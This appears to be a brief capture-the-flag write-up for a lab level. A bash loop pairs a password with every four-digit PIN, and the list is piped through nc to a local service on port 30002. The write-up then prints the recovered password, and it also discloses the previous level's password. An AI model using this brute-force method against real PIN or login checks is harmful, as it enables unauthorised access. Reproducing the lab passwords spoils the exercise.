Since it is manually not possible to check every permutation for a 4 digit pincode we make this task easy by using a loop with the help of bash first I write all the combinations in a file using the bash script
#!/bin/bash
for i in {0..9999}
do 
    echo "gb8KRRCsshuZXI0tUuR6ypOFjiZbf3G8 $i"
done > /tmp/tmp.krOZdbHGyE/mypassword.txt
then used the command 
cat /tmp/tmp.krOZdbHGyE/mypassword.txt | nc localhost 30002
I have put this command in the terminal which gave me the password 
Pwd = iCi86ttT4KSNe1armKiwbQNmB3YJP3q4